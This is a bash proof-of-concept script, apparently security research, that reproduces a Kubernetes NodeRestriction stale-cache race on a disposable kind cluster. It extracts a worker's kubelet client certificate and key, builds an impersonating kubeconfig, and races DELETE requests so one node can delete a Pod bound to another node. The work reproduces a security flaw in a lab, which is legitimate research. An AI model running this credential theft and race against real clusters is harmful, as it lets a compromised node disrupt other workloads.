#!/usr/bin/env bash
set -Eeuo pipefail

: "${K8S_VERSION:?K8S_VERSION must be set}"
: "${NODE_IMAGE:?NODE_IMAGE must be set}"

CLUSTER_NAME="node-delete-stale-pod"
NAMESPACE="node-delete-race-poc"
WORK_DIR="${RUNNER_TEMP:-/tmp}/node-delete-race"
mkdir -p "$WORK_DIR"
ADMIN_KUBECONFIG="$WORK_DIR/admin.kubeconfig"
NODE_CLIENT_PEM="$WORK_DIR/node-client.pem"
NODE_CERT="$WORK_DIR/node-client.crt"
NODE_KEY="$WORK_DIR/node-client.key"
NODE_KUBECONFIG="$WORK_DIR/node.kubeconfig"
CA_FILE="$WORK_DIR/ca.crt"
RESULTS_FILE="$WORK_DIR/delete-results.csv"
OLD_DELETED_MARKER="$WORK_DIR/old-deleted"
RACE_LOG="$WORK_DIR/race.log"

cleanup() {
  if [[ "${KEEP_CLUSTER:-0}" != "1" ]]; then
    kind delete cluster --name "$CLUSTER_NAME" >/dev/null 2>&1 || true
  fi
}
trap cleanup EXIT

cat > "$WORK_DIR/kind.yaml" <<EOF
kind: Cluster
apiVersion: kind.x-k8s.io/v1alpha4
nodes:
- role: control-plane
- role: worker
- role: worker
EOF

echo "[INFO] Create Kubernetes $K8S_VERSION cluster"
kind create cluster --name "$CLUSTER_NAME" --image "$NODE_IMAGE" --config "$WORK_DIR/kind.yaml" --wait 180s
kind export kubeconfig --name "$CLUSTER_NAME" --kubeconfig "$ADMIN_KUBECONFIG"
export KUBECONFIG="$ADMIN_KUBECONFIG"

kubectl version --output=yaml
kubectl wait --for=condition=Ready node --all --timeout=180s

mapfile -t WORKERS < <(kubectl get nodes -o json | jq -r '.items[].metadata.name | select(contains("worker"))' | sort)
if [[ "${#WORKERS[@]}" -ne 2 ]]; then
  echo "[FAIL] Expected two worker nodes"
  kubectl get nodes -o wide
  exit 1
fi
NODE_A="${WORKERS[0]}"
NODE_B="${WORKERS[1]}"
echo "[INFO] Node A (attacker kubelet): $NODE_A"
echo "[INFO] Node B (replacement Pod): $NODE_B"

# Extract the real kubelet client certificate from Node A. A kubelet is allowed
# to DELETE Pods by the Node authorizer; NodeRestriction must ensure that the
# Pod is still bound to that same Node when the deletion is committed.
echo "[INFO] Discover kubelet credential files inside $NODE_A"
docker exec "$NODE_A" sh -c 'for d in /var/lib/kubelet/pki /etc/kubernetes/pki /etc/kubernetes; do echo "--- $d"; ls -la "$d" 2>/dev/null || true; done; find /var/lib/kubelet /etc/kubernetes -maxdepth 5 -type f 2>/dev/null | sort | head -n 80'
NODE_CERT_REAL="$(docker exec "$NODE_A" readlink -f /var/lib/kubelet/pki/kubelet-client-current.pem)"
echo "[INFO] Resolved kubelet client cert path: $NODE_CERT_REAL"
docker cp "$NODE_A:$NODE_CERT_REAL" "$NODE_CLIENT_PEM"
if [[ ! -s "$NODE_CLIENT_PEM" ]]; then
  echo "[FAIL] Resolved kubelet client certificate file is empty"
  exit 1
fi
awk '/-----BEGIN CERTIFICATE-----/{copy=1} copy{print} /-----END CERTIFICATE-----/{exit}' "$NODE_CLIENT_PEM" > "$NODE_CERT"
awk '/-----BEGIN .*PRIVATE KEY-----/{copy=1} copy{print} /-----END .*PRIVATE KEY-----/{if(copy) exit}' "$NODE_CLIENT_PEM" > "$NODE_KEY"
if ! grep -q "BEGIN CERTIFICATE" "$NODE_CERT" || ! grep -q "PRIVATE KEY" "$NODE_KEY"; then
  echo "[FAIL] Could not extract kubelet client certificate and private key"
  openssl x509 -in "$NODE_CLIENT_PEM" -noout -subject || true
  exit 1
fi
SUBJECT="$(openssl x509 -in "$NODE_CERT" -noout -subject)"
echo "[INFO] Kubelet certificate subject: $SUBJECT"
if ! grep -Fq "system:node:$NODE_A" <<<"$SUBJECT"; then
  echo "[FAIL] Extracted certificate does not belong to Node A"
  exit 1
fi

SERVER="$(kubectl config view --minify -o jsonpath='{.clusters[0].cluster.server}')"
CA_DATA="$(kubectl config view --raw --minify -o jsonpath='{.clusters[0].cluster.certificate-authority-data}')"
printf '%s' "$CA_DATA" | base64 -d > "$CA_FILE"
cat > "$NODE_KUBECONFIG" <<EOF
apiVersion: v1
kind: Config
clusters:
- name: kind
  cluster:
    server: $SERVER
    certificate-authority-data: $CA_DATA
users:
- name: node-a
  user:
    client-certificate-data: $(base64 -w0 "$NODE_CERT")
    client-key-data: $(base64 -w0 "$NODE_KEY")
contexts:
- name: node-a
  context:
    cluster: kind
    user: node-a
current-context: node-a
EOF
chmod 600 "$NODE_KUBECONFIG"

kubectl create namespace "$NAMESPACE"
(
  cd "$WORK_DIR"
  GO111MODULE=off go build -o race-delete "$GITHUB_WORKSPACE/security-research/k8s-noderestriction-stale-pod-delete/poc/race-delete.go"
)

# A pod on Node A is intentionally created first so Node A can legitimately
# delete it and knows its stable namespace/name.
run_attempt() {
  local index="$1"
  local pod_name="same-name-$index"
  local old_yaml="$WORK_DIR/old-$index.yaml"
  local new_yaml="$WORK_DIR/new-$index.yaml"
  local new_json="$WORK_DIR/new-$index.json"
  local old_json="$WORK_DIR/old-$index.json"
  local old_uid new_uid
  rm -f "$OLD_DELETED_MARKER" "$RESULTS_FILE" "$RACE_LOG"

  cat > "$old_yaml" <<EOF
apiVersion: v1
kind: Pod
metadata:
  name: $pod_name
  namespace: $NAMESPACE
spec:
  nodeName: $NODE_A
  restartPolicy: Always
  terminationGracePeriodSeconds: 30
  containers:
  - name: sleeper
    image: registry.k8s.io/pause:3.10
    imagePullPolicy: IfNotPresent
EOF
  cat > "$new_yaml" <<EOF
apiVersion: v1
kind: Pod
metadata:
  name: $pod_name
  namespace: $NAMESPACE
spec:
  nodeName: $NODE_B
  restartPolicy: Always
  terminationGracePeriodSeconds: 30
  containers:
  - name: sleeper
    image: registry.k8s.io/pause:3.10
    imagePullPolicy: IfNotPresent
EOF

  kubectl create -f "$old_yaml" -o json > "$old_json"
  old_uid="$(jq -er '.metadata.uid' "$old_json")"
  kubectl -n "$NAMESPACE" wait --for=condition=Ready "pod/$pod_name" --timeout=120s

  # Control: Node A can GET the old Pod because it is genuinely assigned to A.
  kubectl --kubeconfig="$NODE_KUBECONFIG" -n "$NAMESPACE" get pod "$pod_name" -o json >/dev/null

  echo "[INFO] Attempt $index: old Pod $pod_name UID=$old_uid on $NODE_A"
  echo "[INFO] Start concurrent DELETEs using Node A's real kubelet certificate"
  RESULTS_FILE="$RESULTS_FILE" OLD_DELETED_MARKER="$OLD_DELETED_MARKER" \
    "$WORK_DIR/race-delete" "$SERVER" "$CA_FILE" "$NODE_CERT" "$NODE_KEY" "$NAMESPACE" "$pod_name" "$old_uid" 5 64 > "$RACE_LOG" 2>&1 &
  local race_pid=$!

  # Wait only for Node A to delete the old Pod. The same-name replacement is
  # created immediately while NodeRestriction's Pod informer may still hold
  # the old Node-A object. The attacker keeps issuing DELETE requests.
  local old_deleted=0
  for _ in $(seq 1 400); do
    if [[ -f "$OLD_DELETED_MARKER" ]]; then
      old_deleted=1
      break
    fi
    sleep 0.005
  done
  if [[ "$old_deleted" -ne 1 ]]; then
    echo "[INFO] Race client did not delete the old Pod during this attempt"
    wait "$race_pid" || true
    cat "$RACE_LOG"
    return 1
  fi

  # Create the new Pod with the same namespace/name but on the other worker.
  # Retry only while the old Pod deletion has not become visible in storage.
  local created=0
  for _ in $(seq 1 100); do
    if kubectl create -f "$new_yaml" -o json > "$new_json" 2>"$WORK_DIR/create.err"; then
      created=1
      break
    fi
    sleep 0.005
  done
  if [[ "$created" -ne 1 ]]; then
    echo "[FAIL] Could not create replacement Pod on Node B"
    cat "$WORK_DIR/create.err"
    kill "$race_pid" 2>/dev/null || true
    wait "$race_pid" || true
    return 1
  fi
  new_uid="$(jq -er '.metadata.uid' "$new_json")"
  echo "[INFO] Replacement Pod $pod_name UID=$new_uid on $NODE_B"

  wait "$race_pid" || true
  cat "$RACE_LOG"
  if [[ -f "$RESULTS_FILE" ]] && awk -F, -v uid="$new_uid" '$3 == uid && $4 != "" {found=1} END{exit !found}' "$RESULTS_FILE"; then
    echo "[PROOF] Node A forced replacement Pod UID=$new_uid on Node B=$NODE_B into Terminating"
    return 0
  fi

  # Give informers time to converge, then verify the non-racy control is denied.
  sleep 1
  if kubectl --kubeconfig="$NODE_KUBECONFIG" -n "$NAMESPACE" delete pod "$pod_name" --grace-period=0 --wait=false >"$WORK_DIR/negative.out" 2>&1; then
    echo "[WARN] Node A DELETE still succeeded after cache convergence; inspect response"
    cat "$WORK_DIR/negative.out"
    return 1
  fi
  if ! grep -Eqi 'forbidden|403|can only delete pods' "$WORK_DIR/negative.out"; then
    echo "[WARN] Negative control failed for an unexpected reason"
    cat "$WORK_DIR/negative.out"
  else
    echo "[PASS] After cache convergence, Node A cannot delete the replacement Pod on Node B"
  fi
  kubectl -n "$NAMESPACE" delete pod "$pod_name" --grace-period=0 --wait=true >/dev/null 2>&1 || true
  return 1
}

for attempt in $(seq 1 12); do
  if run_attempt "$attempt"; then
    echo "[RESULT] Stale NodeRestriction Pod lister authorized cross-node deletion on Kubernetes $K8S_VERSION"
    exit 0
  fi
done

echo "[NO-REPRO] No stale-cache window was hit in 12 concurrent attempts on Kubernetes $K8S_VERSION"
exit 1
